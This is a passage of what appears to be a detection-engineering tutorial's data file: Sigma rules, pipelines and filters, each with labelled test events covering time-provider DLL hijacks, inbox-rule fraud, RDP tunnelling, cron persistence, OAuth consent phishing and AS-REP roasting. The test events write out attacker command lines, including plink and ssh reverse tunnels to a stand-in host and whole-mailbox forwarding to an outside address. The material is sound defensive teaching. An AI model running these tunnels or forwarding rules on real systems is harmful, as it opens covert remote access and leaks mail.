id: 0d6f3a52-8c1e-4b7a-9f2d-5e4a1c7b3d90
logsource:
  product: windows
  category: registry_set
detection:
  selection:
    TargetObject|contains: '\\Services\\W32Time\\TimeProviders\\'
    TargetObject|endswith: '\\DllName'
  filter_main_stock:
    Details:
      - '%systemroot%\\system32\\w32time.dll'
      - 'C:\\Windows\\SYSTEM32\\w32time.DLL'
      - '%SystemRoot%\\System32\\vmictimeprovider.dll'
  condition: selection and not filter_main_stock
level: high
`,pipelines:[],filters:[`title: VMware Tools time provider
logsource:
  product: windows
  category: registry_set
filter:
  rules:
    - 0d6f3a52-8c1e-4b7a-9f2d-5e4a1c7b3d90 # Time provider DLL set to an unknown path
  selection:
    Image|endswith: '\\Windows\\System32\\msiexec.exe'
    Details: 'C:\\Program Files\\VMware\\VMware Tools\\vmwTimeProvider\\vmwTimeProvider.dll'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`secops@secops_udm`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker registers a new provider named AtomicTest", "EventID": 13, "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "TargetObject": "HKLM\\\\System\\\\CurrentControlSet\\\\Services\\\\W32Time\\\\TimeProviders\\\\AtomicTest\\\\DllName", "Details": "C:\\\\Users\\\\Public\\\\AtomicTest.dll"},
  {"_expect": true, "_note": "An attacker overwrites the built-in NtpServer provider with their DLL", "EventID": 13, "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "TargetObject": "HKLM\\\\System\\\\CurrentControlSet\\\\Services\\\\W32Time\\\\TimeProviders\\\\NtpServer\\\\DllName", "Details": "C:\\\\Users\\\\Public\\\\AtomicTest.dll"},
  {"_expect": false, "_note": "A Windows update rewrites the stock NtpClient DLL path", "EventID": 13, "EventType": "SetValue", "Image": "C:\\\\Windows\\\\servicing\\\\TrustedInstaller.exe", "TargetObject": "HKLM\\\\System\\\\CurrentControlSet\\\\Services\\\\W32Time\\\\TimeProviders\\\\NtpClient\\\\DllName", "Details": "%systemroot%\\\\system32\\\\w32time.dll"},
  {"_expect": true, "_note": "An attacker drops a DLL named w32time.dll in a public folder", "EventID": 13, "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "TargetObject": "HKLM\\\\System\\\\CurrentControlSet\\\\Services\\\\W32Time\\\\TimeProviders\\\\NtpServer\\\\DllName", "Details": "C:\\\\Users\\\\Public\\\\w32time.dll"},
  {"_expect": false, "_note": "The VMware Tools installer registers its time provider", "EventID": 13, "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\msiexec.exe", "TargetObject": "HKLM\\\\System\\\\CurrentControlSet\\\\Services\\\\W32Time\\\\TimeProviders\\\\vmwTimeProvider\\\\DllName", "Details": "C:\\\\Program Files\\\\VMware\\\\VMware Tools\\\\vmwTimeProvider\\\\vmwTimeProvider.dll"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`hunting-time-source-changes`,text:`Hunting time source changes`},title:`Time sync configuration changed on Linux`,rule:`title: Time sync configuration changed on Linux
logsource:
  product: linux
  category: file_event
detection:
  selection:
    TargetFilename:
      - '/etc/chrony.conf'
      - '/etc/chrony/chrony.conf'
      - '/etc/ntp.conf'
      - '/etc/ntpsec/ntp.conf'
      - '/etc/systemd/timesyncd.conf'
  condition: selection
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A shell user rewrites the chrony peer list", "Image": "/usr/bin/vim.basic", "TargetFilename": "/etc/chrony/chrony.conf"},
  {"_expect": false, "_note": "A drop-in under the sources directory, which this rule misses", "Image": "/usr/bin/tee", "TargetFilename": "/etc/chrony/sources.d/rogue.sources"}
]
`}],"deeper/inbox-rules":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`Inbox rule with finance keywords`,rule:`title: Inbox rule with finance keywords
logsource:
  product: m365
  service: audit
detection:
  selection:
    Operation: New-InboxRule
    Parameters.Value|contains:
      - invoice
      - payment
      - payroll
      - wire transfer
  condition: selection
level: medium
`,pipelines:[{yaml:`name: Splunk Office 365 add-on JSON paths
priority: 100
transformations:
  - id: splunk_json_arrays
    type: field_name_mapping
    mapping:
      Parameters.Name: Parameters{}.Name
      Parameters.Value: Parameters{}.Value
`,target:`splunk`}],filters:[],targets:[`splunk`,`esql`,`athena`],events:`[
  {"_expect": true, "_note": "An attacker hides invoice and payment threads in RSS Feeds", "Operation": "New-InboxRule", "Workload": "Exchange", "RecordType": 1, "ResultStatus": "True", "UserId": "alice@contoso.com", "ClientIP": "203.0.113.45:26386", "AppPoolName": "MSExchangeOWAAppPool", "Parameters": [{"Name": "Name", "Value": "."}, {"Name": "SubjectOrBodyContainsWords", "Value": "invoice;payment"}, {"Name": "MoveToFolder", "Value": "RSS Feeds"}, {"Name": "MarkAsRead", "Value": "True"}, {"Name": "StopProcessingRules", "Value": "True"}]},
  {"_expect": true, "_note": "An attacker archives and marks read all mail from the supplier they are defrauding", "Operation": "New-InboxRule", "Workload": "Exchange", "RecordType": 1, "ResultStatus": "True", "UserId": "alice@contoso.com", "ClientIP": "203.0.113.45:26390", "AppPoolName": "MSExchangeOWAAppPool", "Parameters": [{"Name": "Name", "Value": ".."}, {"Name": "FromAddressContainsWords", "Value": "fabrikam.com"}, {"Name": "MoveToFolder", "Value": "Archive"}, {"Name": "MarkAsRead", "Value": "True"}]},
  {"_expect": true, "_note": "An attacker edits the user's existing rule to delete warnings from colleagues", "Operation": "Set-InboxRule", "Workload": "Exchange", "RecordType": 1, "ResultStatus": "True", "UserId": "alice@contoso.com", "ClientIP": "203.0.113.45:26401", "AppPoolName": "MSExchangeOWAAppPool", "Parameters": [{"Name": "Identity", "Value": "Newsletters"}, {"Name": "SubjectOrBodyContainsWords", "Value": "hacked;phishing;did you send"}, {"Name": "DeleteMessage", "Value": "True"}]},
  {"_expect": false, "_note": "A finance clerk files supplier invoices in an Accounts Payable folder", "Operation": "New-InboxRule", "Workload": "Exchange", "RecordType": 1, "ResultStatus": "True", "UserId": "bob@contoso.com", "ClientIP": "192.0.2.10:51234", "AppPoolName": "MSExchangeOWAAppPool", "Parameters": [{"Name": "Name", "Value": "Supplier invoices"}, {"Name": "SubjectOrBodyContainsWords", "Value": "invoice"}, {"Name": "MoveToFolder", "Value": "Accounts Payable"}]},
  {"_expect": false, "_note": "A user files newsletters in their own folder", "Operation": "New-InboxRule", "Workload": "Exchange", "RecordType": 1, "ResultStatus": "True", "UserId": "carol@contoso.com", "ClientIP": "192.0.2.11:49822", "AppPoolName": "MSExchangeOWAAppPool", "Parameters": [{"Name": "Name", "Value": "Newsletters"}, {"Name": "FromAddressContainsWords", "Value": "news.example.com"}, {"Name": "MoveToFolder", "Value": "Newsletters"}]},
  {"_expect": true, "_note": "An attacker forwards the whole mailbox to an outside address and keeps a copy in place", "Operation": "Set-Mailbox", "Workload": "Exchange", "RecordType": 1, "ResultStatus": "True", "UserId": "alice@contoso.com", "ClientIP": "203.0.113.45:26412", "AppPoolName": "MSExchangeOWAAppPool", "Parameters": [{"Name": "Identity", "Value": "alice@contoso.com"}, {"Name": "ForwardingSmtpAddress", "Value": "smtp:alice.payments@example.net"}, {"Name": "DeliverToMailboxAndForward", "Value": "True"}]}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`Inbox rule or mailbox forwarding that hides or exports mail`,rule:`title: Inbox rule or mailbox forwarding that hides or exports mail
id: 8e2d4c71-5b3a-4f09-9c6e-1a7f3d2b8e54
logsource:
  product: m365
  service: audit
detection:
  selection_rule:
    Operation:
      - New-InboxRule
      - Set-InboxRule
  selection_rule_action:
    Parameters.Name:
      - DeleteMessage
      - SoftDeleteMessage
      - ForwardTo
      - ForwardAsAttachmentTo
      - RedirectTo
  selection_rule_folder:
    Parameters.Value:
      - RSS Feeds
      - RSS Subscriptions
      - Conversation History
      - Archive
      - Junk Email
      - Deleted Items
  selection_mailbox:
    Operation: Set-Mailbox
    Parameters.Name:
      - ForwardingSmtpAddress
      - ForwardingAddress
  condition: (selection_rule and 1 of selection_rule_*) or selection_mailbox
level: medium
`,pipelines:[{yaml:`name: Splunk Office 365 add-on JSON paths
priority: 100
transformations:
  - id: splunk_json_arrays
    type: field_name_mapping
    mapping:
      Parameters.Name: Parameters{}.Name
      Parameters.Value: Parameters{}.Value
`,target:`splunk`}],filters:[`title: Mailbox forwarding by the offboarding automation
logsource:
  product: m365
  service: audit
filter:
  rules:
    - 8e2d4c71-5b3a-4f09-9c6e-1a7f3d2b8e54 # Inbox rule or mailbox forwarding that hides or exports mail
  offboarding:
    Operation: Set-Mailbox
    UserId: svc-offboarding@contoso.com
  condition: not offboarding
`],targets:[`splunk`,`esql`,`athena`],events:`[
  {"_expect": true, "_note": "An attacker hides invoice and payment threads in RSS Feeds", "Operation": "New-InboxRule", "Workload": "Exchange", "RecordType": 1, "ResultStatus": "True", "UserId": "alice@contoso.com", "ClientIP": "203.0.113.45:26386", "AppPoolName": "MSExchangeOWAAppPool", "Parameters": [{"Name": "Name", "Value": "."}, {"Name": "SubjectOrBodyContainsWords", "Value": "invoice;payment"}, {"Name": "MoveToFolder", "Value": "RSS Feeds"}, {"Name": "MarkAsRead", "Value": "True"}, {"Name": "StopProcessingRules", "Value": "True"}]},
  {"_expect": true, "_note": "An attacker archives and marks read all mail from the supplier they are defrauding", "Operation": "New-InboxRule", "Workload": "Exchange", "RecordType": 1, "ResultStatus": "True", "UserId": "alice@contoso.com", "ClientIP": "203.0.113.45:26390", "AppPoolName": "MSExchangeOWAAppPool", "Parameters": [{"Name": "Name", "Value": ".."}, {"Name": "FromAddressContainsWords", "Value": "fabrikam.com"}, {"Name": "MoveToFolder", "Value": "Archive"}, {"Name": "MarkAsRead", "Value": "True"}]},
  {"_expect": true, "_note": "An attacker edits the user's existing rule to delete warnings from colleagues", "Operation": "Set-InboxRule", "Workload": "Exchange", "RecordType": 1, "ResultStatus": "True", "UserId": "alice@contoso.com", "ClientIP": "203.0.113.45:26401", "AppPoolName": "MSExchangeOWAAppPool", "Parameters": [{"Name": "Identity", "Value": "Newsletters"}, {"Name": "SubjectOrBodyContainsWords", "Value": "hacked;phishing;did you send"}, {"Name": "DeleteMessage", "Value": "True"}]},
  {"_expect": false, "_note": "A finance clerk files supplier invoices in an Accounts Payable folder", "Operation": "New-InboxRule", "Workload": "Exchange", "RecordType": 1, "ResultStatus": "True", "UserId": "bob@contoso.com", "ClientIP": "192.0.2.10:51234", "AppPoolName": "MSExchangeOWAAppPool", "Parameters": [{"Name": "Name", "Value": "Supplier invoices"}, {"Name": "SubjectOrBodyContainsWords", "Value": "invoice"}, {"Name": "MoveToFolder", "Value": "Accounts Payable"}]},
  {"_expect": false, "_note": "A user files newsletters in their own folder", "Operation": "New-InboxRule", "Workload": "Exchange", "RecordType": 1, "ResultStatus": "True", "UserId": "carol@contoso.com", "ClientIP": "192.0.2.11:49822", "AppPoolName": "MSExchangeOWAAppPool", "Parameters": [{"Name": "Name", "Value": "Newsletters"}, {"Name": "FromAddressContainsWords", "Value": "news.example.com"}, {"Name": "MoveToFolder", "Value": "Newsletters"}]},
  {"_expect": true, "_note": "An attacker forwards the whole mailbox to an outside address and keeps a copy in place", "Operation": "Set-Mailbox", "Workload": "Exchange", "RecordType": 1, "ResultStatus": "True", "UserId": "alice@contoso.com", "ClientIP": "203.0.113.45:26412", "AppPoolName": "MSExchangeOWAAppPool", "Parameters": [{"Name": "Identity", "Value": "alice@contoso.com"}, {"Name": "ForwardingSmtpAddress", "Value": "smtp:alice.payments@example.net"}, {"Name": "DeliverToMailboxAndForward", "Value": "True"}]},
  {"_expect": false, "_note": "The offboarding account forwards a leaver's mailbox to their manager", "Operation": "Set-Mailbox", "Workload": "Exchange", "RecordType": 1, "ResultStatus": "True", "UserId": "svc-offboarding@contoso.com", "ClientIP": "192.0.2.20:443", "AppPoolName": "", "Parameters": [{"Name": "Identity", "Value": "dave@contoso.com"}, {"Name": "ForwardingAddress", "Value": "erin@contoso.com"}]}
]
`}],"deeper/rdp-tunnelling":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`RDP logon from loopback`,rule:`title: RDP logon from loopback
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4624
    IpAddress: '127.0.0.1'
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`secops@secops_udm`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker connects over a plink reverse tunnel", "EventID": 4624, "LogonType": "10", "IpAddress": "127.0.0.1", "TargetUserName": "jsmith", "Computer": "WS05.contoso.com"},
  {"_expect": true, "_note": "An attacker connects over an OpenSSH tunnel that resolved localhost to IPv6", "EventID": 4624, "LogonType": "10", "IpAddress": "::1", "TargetUserName": "jsmith", "Computer": "WS05.contoso.com"},
  {"_expect": false, "_note": "A user logs on at the console, which Windows also records from 127.0.0.1", "EventID": 4624, "LogonType": "2", "IpAddress": "127.0.0.1", "TargetUserName": "amoss", "Computer": "WS05.contoso.com"},
  {"_expect": false, "_note": "An admin connects with RDP from a jump host", "EventID": 4624, "LogonType": "10", "IpAddress": "192.0.2.25", "TargetUserName": "adm_jdoe", "Computer": "SRV12.contoso.com"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`RDP logon from loopback`,rule:`title: RDP logon from loopback
id: 8a3f6d29-1c4e-4b7a-9e50-3d2b7f1c6a48
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4624
    LogonType: '10'
  selection_loopback:
    - IpAddress|cidr: '127.0.0.0/8'
    - IpAddress: '::1'
  condition: all of selection*
level: high
`,pipelines:[],filters:[`title: Contoso payroll servers take RDP through the SSH bastion
logsource:
  product: windows
  service: security
filter:
  rules:
    - 8a3f6d29-1c4e-4b7a-9e50-3d2b7f1c6a48 # RDP logon from loopback
  selection:
    Computer|startswith: 'PAY'
    TargetUserName|startswith: 'adm_'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker connects over a plink reverse tunnel", "EventID": 4624, "LogonType": "10", "IpAddress": "127.0.0.1", "TargetUserName": "jsmith", "Computer": "WS05.contoso.com"},
  {"_expect": true, "_note": "An attacker connects over an OpenSSH tunnel that resolved localhost to IPv6", "EventID": 4624, "LogonType": "10", "IpAddress": "::1", "TargetUserName": "jsmith", "Computer": "WS05.contoso.com"},
  {"_expect": false, "_note": "A user logs on at the console, which Windows also records from 127.0.0.1", "EventID": 4624, "LogonType": "2", "IpAddress": "127.0.0.1", "TargetUserName": "amoss", "Computer": "WS05.contoso.com"},
  {"_expect": false, "_note": "An admin connects with RDP from a jump host", "EventID": 4624, "LogonType": "10", "IpAddress": "192.0.2.25", "TargetUserName": "adm_jdoe", "Computer": "SRV12.contoso.com"},
  {"_expect": false, "_note": "An admin reaches a payroll server through the SSH bastion", "EventID": 4624, "LogonType": "10", "IpAddress": "127.0.0.1", "TargetUserName": "adm_jdoe", "Computer": "PAY01.contoso.com"},
  {"_expect": true, "_note": "An attacker tunnels into the same payroll server as a normal user", "EventID": 4624, "LogonType": "10", "IpAddress": "127.0.0.1", "TargetUserName": "jsmith", "Computer": "PAY01.contoso.com"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`the-tunnel-command`,text:`The tunnel command`},title:`RDP forwarded through plink or ssh`,rule:`title: RDP forwarded through plink or ssh
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith:
        - '\\plink.exe'
        - '\\ssh.exe'
    - OriginalFileName: 'Plink'
  selection_cli_rdp:
    CommandLine|contains: ':3389'
  selection_cli_socks:
    CommandLine|re: ' -R \\d+( |$)'
  condition: selection_img and 1 of selection_cli_*
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker publishes the workstation's RDP port with plink over port 443", "Image": "C:\\\\Users\\\\Public\\\\plink.exe", "OriginalFileName": "Plink", "CommandLine": "plink.exe -ssh -P 443 -R 13389:127.0.0.1:3389 tunnel@203.0.113.10"},
  {"_expect": true, "_note": "An attacker renames plink to look like an updater", "Image": "C:\\\\ProgramData\\\\Updater\\\\upd.exe", "OriginalFileName": "Plink", "CommandLine": "upd.exe -ssh -P 22 -R 13389:127.0.0.1:3389 tunnel@203.0.113.10"},
  {"_expect": true, "_note": "An attacker uses the built-in OpenSSH client", "Image": "C:\\\\Windows\\\\System32\\\\OpenSSH\\\\ssh.exe", "OriginalFileName": "ssh.exe", "CommandLine": "ssh.exe -N -R 13389:localhost:3389 tunnel@203.0.113.10"},
  {"_expect": true, "_note": "An attacker opens a reverse SOCKS proxy into the network with OpenSSH", "Image": "C:\\\\Windows\\\\System32\\\\OpenSSH\\\\ssh.exe", "OriginalFileName": "ssh.exe", "CommandLine": "ssh.exe -N -R 1080 tunnel@203.0.113.10"},
  {"_expect": false, "_note": "A developer forwards a database port through the bastion", "Image": "C:\\\\Windows\\\\System32\\\\OpenSSH\\\\ssh.exe", "OriginalFileName": "ssh.exe", "CommandLine": "ssh.exe -L 5432:db01.contoso.com:5432 jdoe@bastion.contoso.com"}
]
`}],"deeper/cron-persistence":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`New cron file created`,rule:`title: New cron file created
logsource:
  product: linux
  category: file_event
detection:
  selection_cron_dirs:
    TargetFilename|startswith:
      - '/etc/cron.d/'
      - '/etc/cron.daily/'
      - '/etc/cron.hourly/'
      - '/etc/cron.monthly/'
      - '/etc/cron.weekly/'
      - '/var/spool/cron/crontabs/'
      - '/var/spool/cron/root'
  selection_cron_files:
    TargetFilename|contains: '/etc/crontab'
  condition: 1 of selection_*
level: low
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`sentinel_one_pq`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A web shell installs a crontab for www-data on Ubuntu", "Image": "/usr/bin/crontab", "User": "www-data", "TargetFilename": "/var/spool/cron/crontabs/www-data", "Computer": "web01.contoso.com"},
  {"_expect": true, "_note": "An attacker with root drops a file into cron.d", "Image": "/usr/bin/bash", "User": "root", "TargetFilename": "/etc/cron.d/0anacron-update", "Computer": "web01.contoso.com"},
  {"_expect": true, "_note": "The same web shell technique on a Red Hat host, as the apache user", "Image": "/usr/bin/crontab", "User": "apache", "TargetFilename": "/var/spool/cron/apache", "Computer": "db02.contoso.com"},
  {"_expect": true, "_note": "An attacker writes a systemd user timer as the postgres account", "Image": "/usr/bin/bash", "User": "postgres", "TargetFilename": "/var/lib/pgsql/.config/systemd/user/pg-maint.timer", "Computer": "db02.contoso.com"},
  {"_expect": false, "_note": "dpkg upgrades logrotate and rewrites its daily cron script", "Image": "/usr/bin/dpkg", "User": "root", "TargetFilename": "/etc/cron.daily/logrotate", "Computer": "web01.contoso.com"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`Cron file or systemd timer created`,rule:`title: Cron file or systemd timer created
id: 5a1f6c2e-8b3d-4e7a-9c40-2f6d8e1b3a75
logsource:
  product: linux
  category: file_event
detection:
  selection_cron_dirs:
    TargetFilename|startswith:
      - '/etc/cron.'
      - '/var/spool/cron/'
  selection_cron_files:
    TargetFilename: '/etc/crontab'
  selection_systemd_dir:
    TargetFilename|contains:
      - '/systemd/system/'
      - '/systemd/user/'
  selection_systemd_unit:
    TargetFilename|endswith:
      - '.timer'
      - '.service'
  condition: 1 of selection_cron_* or all of selection_systemd_*
level: medium
`,pipelines:[],filters:[`title: Package managers and Puppet write scheduler files
logsource:
  product: linux
  category: file_event
filter:
  rules:
    - 5a1f6c2e-8b3d-4e7a-9c40-2f6d8e1b3a75 # Cron file or systemd timer created
  selection:
    Image:
      - '/usr/bin/dpkg'
      - '/usr/bin/rpm'
      - '/usr/bin/dnf'
      - '/usr/bin/yum'
      - '/opt/puppetlabs/puppet/bin/ruby'
  condition: not selection
`],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`sentinel_one_pq`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A web shell installs a crontab for www-data on Ubuntu", "Image": "/usr/bin/crontab", "User": "www-data", "TargetFilename": "/var/spool/cron/crontabs/www-data", "Computer": "web01.contoso.com"},
  {"_expect": true, "_note": "An attacker with root drops a file into cron.d", "Image": "/usr/bin/bash", "User": "root", "TargetFilename": "/etc/cron.d/0anacron-update", "Computer": "web01.contoso.com"},
  {"_expect": true, "_note": "The same web shell technique on a Red Hat host, as the apache user", "Image": "/usr/bin/crontab", "User": "apache", "TargetFilename": "/var/spool/cron/apache", "Computer": "db02.contoso.com"},
  {"_expect": true, "_note": "An attacker writes a systemd user timer as the postgres account", "Image": "/usr/bin/bash", "User": "postgres", "TargetFilename": "/var/lib/pgsql/.config/systemd/user/pg-maint.timer", "Computer": "db02.contoso.com"},
  {"_expect": true, "_note": "An attacker with root adds a system timer and its service", "Image": "/usr/bin/cp", "User": "root", "TargetFilename": "/etc/systemd/system/systemd-netcheck.service", "Computer": "web01.contoso.com"},
  {"_expect": false, "_note": "systemctl enable creates a symlink directory for an existing unit", "Image": "/usr/bin/systemctl", "User": "root", "TargetFilename": "/etc/systemd/system/multi-user.target.wants", "Computer": "web01.contoso.com"},
  {"_expect": false, "_note": "dpkg upgrades logrotate and rewrites its daily cron script", "Image": "/usr/bin/dpkg", "User": "root", "TargetFilename": "/etc/cron.daily/logrotate", "Computer": "web01.contoso.com"},
  {"_expect": true, "_note": "An attacker runs a copy of dpkg from /tmp to write a cron file", "Image": "/tmp/dpkg", "User": "root", "TargetFilename": "/etc/cron.d/dpkg-cleanup", "Computer": "web01.contoso.com"}
]
`}],"deeper/oauth-consent":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!1,fails:[],section:{id:`copying-the-sigmahq-rule`,text:`Copying the SigmaHQ rule`},title:`End user consent to an application`,rule:`title: End user consent to an application
logsource:
  product: azure
  service: auditlogs
detection:
  selection:
    ConsentContext.IsAdminConsent: 'false'
  condition: selection
level: low
`,pipelines:[{yaml:`name: Entra ID audit logs in Sentinel
priority: 100
transformations:
  - id: auditlogs_flatten
    type: field_name_mapping
    mapping:
      TargetResources.modifiedProperties.newValue: TargetResources
postprocessing:
  - id: auditlogs_table
    type: replace
    pattern: '^'
    replacement: "AuditLogs\\n| where "
`,target:`kusto`}],filters:[],targets:[`kusto`,`splunk`,`esql`],events:`[
  {"_expect": true, "_note": "Alice grants a phishing app mail and file access", "OperationName": "Consent to application", "Result": "success", "InitiatedBy": {"user": {"userPrincipalName": "alice@contoso.com", "ipAddress": "203.0.113.45"}}, "TargetResources": [{"displayName": "Document Viewer", "modifiedProperties": [{"displayName": "ConsentContext.IsAdminConsent", "newValue": "\\"False\\""}, {"displayName": "ConsentAction.Permissions", "newValue": "\\"[] => [[Scope: Mail.Read Files.ReadWrite.All offline_access User.Read]]\\""}]}]},
  {"_expect": false, "_note": "Bob signs in to a calendar app that only reads his profile", "OperationName": "Consent to application", "Result": "success", "InitiatedBy": {"user": {"userPrincipalName": "bob@contoso.com", "ipAddress": "192.0.2.10"}}, "TargetResources": [{"displayName": "Contoso Calendar", "modifiedProperties": [{"displayName": "ConsentContext.IsAdminConsent", "newValue": "\\"False\\""}, {"displayName": "ConsentAction.Permissions", "newValue": "\\"[] => [[Scope: User.Read openid profile]]\\""}]}]},
  {"_expect": false, "_note": "An administrator updates an app's reply URL", "OperationName": "Update application", "Result": "success", "InitiatedBy": {"user": {"userPrincipalName": "carol@contoso.com", "ipAddress": "192.0.2.11"}}, "TargetResources": [{"displayName": "Contoso Portal", "modifiedProperties": [{"displayName": "AppAddress", "newValue": "\\"https://portal.contoso.com/signin\\""}]}]}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`User consented to an app with mail or file access`,rule:`title: User consented to an app with mail or file access
id: 5a9c3e71-2f4b-4d86-b1e0-7c3d9f2a6b18
logsource:
  product: azure
  service: auditlogs
detection:
  selection:
    OperationName: Consent to application
    Result: success
  selection_scope:
    TargetResources.modifiedProperties.newValue|contains:
      - 'Mail.Read'
      - 'Mail.Send'
      - 'MailboxSettings.ReadWrite'
      - 'Files.Read'
      - 'full_access_as_user'
      - 'EWS.AccessAsUser.All'
      - 'IMAP.AccessAsUser.All'
  condition: all of selection*
level: medium
`,pipelines:[{yaml:`name: Entra ID audit logs in Sentinel
priority: 100
transformations:
  - id: auditlogs_flatten
    type: field_name_mapping
    mapping:
      TargetResources.modifiedProperties.newValue: TargetResources
postprocessing:
  - id: auditlogs_table
    type: replace
    pattern: '^'
    replacement: "AuditLogs\\n| where "
`,target:`kusto`}],filters:[],targets:[`kusto`,`splunk`,`esql`,`athena`],events:`[
  {"_expect": true, "_note": "Alice grants a phishing app mail and file access", "OperationName": "Consent to application", "Result": "success", "InitiatedBy": {"user": {"userPrincipalName": "alice@contoso.com", "ipAddress": "203.0.113.45"}}, "TargetResources": [{"displayName": "Document Viewer", "modifiedProperties": [{"displayName": "ConsentContext.IsAdminConsent", "newValue": "\\"False\\""}, {"displayName": "ConsentAction.Permissions", "newValue": "\\"[] => [[Scope: Mail.Read Files.ReadWrite.All offline_access User.Read]]\\""}]}]},
  {"_expect": false, "_note": "Bob signs in to a calendar app that only reads his profile", "OperationName": "Consent to application", "Result": "success", "InitiatedBy": {"user": {"userPrincipalName": "bob@contoso.com", "ipAddress": "192.0.2.10"}}, "TargetResources": [{"displayName": "Contoso Calendar", "modifiedProperties": [{"displayName": "ConsentContext.IsAdminConsent", "newValue": "\\"False\\""}, {"displayName": "ConsentAction.Permissions", "newValue": "\\"[] => [[Scope: User.Read openid profile]]\\""}]}]},
  {"_expect": false, "_note": "An administrator updates an app's reply URL", "OperationName": "Update application", "Result": "success", "InitiatedBy": {"user": {"userPrincipalName": "carol@contoso.com", "ipAddress": "192.0.2.11"}}, "TargetResources": [{"displayName": "Contoso Portal", "modifiedProperties": [{"displayName": "AppAddress", "newValue": "\\"https://portal.contoso.com/signin\\""}]}]},
  {"_expect": false, "_note": "Consent is blocked by the risky app policy", "OperationName": "Consent to application", "Result": "failure", "InitiatedBy": {"user": {"userPrincipalName": "dave@contoso.com", "ipAddress": "203.0.113.46"}}, "TargetResources": [{"displayName": "Document Viewer", "modifiedProperties": [{"displayName": "ConsentAction.Permissions", "newValue": "\\"[] => [[Scope: Mail.Read offline_access]]\\""}]}]}
]
`}],"deeper/asrep-roasting":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`AS-REP roasting`,rule:`title: AS-REP roasting
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4768
    Status: '0x0'
    ServiceName: krbtgt
    PreAuthType: '0'
    TicketEncryptionType: '0x17'
  condition: selection
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker runs Rubeus asreproast for svc_print with its default RC4 request", "EventID": 4768, "Status": "0x0", "ServiceName": "krbtgt", "TargetUserName": "svc_print", "PreAuthType": "0", "TicketEncryptionType": "0x17", "IpAddress": "::ffff:198.51.100.40"},
  {"_expect": true, "_note": "An attacker roasts the same account and asks for AES256 to dodge RC4 rules", "EventID": 4768, "Status": "0x0", "ServiceName": "krbtgt", "TargetUserName": "svc_print", "PreAuthType": "0", "TicketEncryptionType": "0x12", "IpAddress": "::ffff:198.51.100.40"},
  {"_expect": false, "_note": "A user logs on to a workstation with a password", "EventID": 4768, "Status": "0x0", "ServiceName": "krbtgt", "TargetUserName": "amoss", "PreAuthType": "2", "TicketEncryptionType": "0x12", "IpAddress": "::ffff:192.0.2.51"},
  {"_expect": false, "_note": "An old RC4 client logs on with pre-authentication", "EventID": 4768, "Status": "0x0", "ServiceName": "krbtgt", "TargetUserName": "kiosk01", "PreAuthType": "2", "TicketEncryptionType": "0x17", "IpAddress": "::ffff:192.0.2.70"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`AS-REP roasting`,rule:`title: AS-REP roasting
id: 4f1c2a8e-7b3d-4e9a-a6c5-1d8e2f7b9c30
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4768
    Status: '0x0'
    PreAuthType: '0'
  condition: selection
level: medium
`,pipelines:[],filters:[`title: Contoso document scanner skips pre-authentication
logsource:
  product: windows
  service: security
filter:
  rules:
    - 4f1c2a8e-7b3d-4e9a-a6c5-1d8e2f7b9c30 # AS-REP roasting
  selection:
    TargetUserName: svc_scanfeed
    IpAddress: '::ffff:192.0.2.80'
  condition: not selection
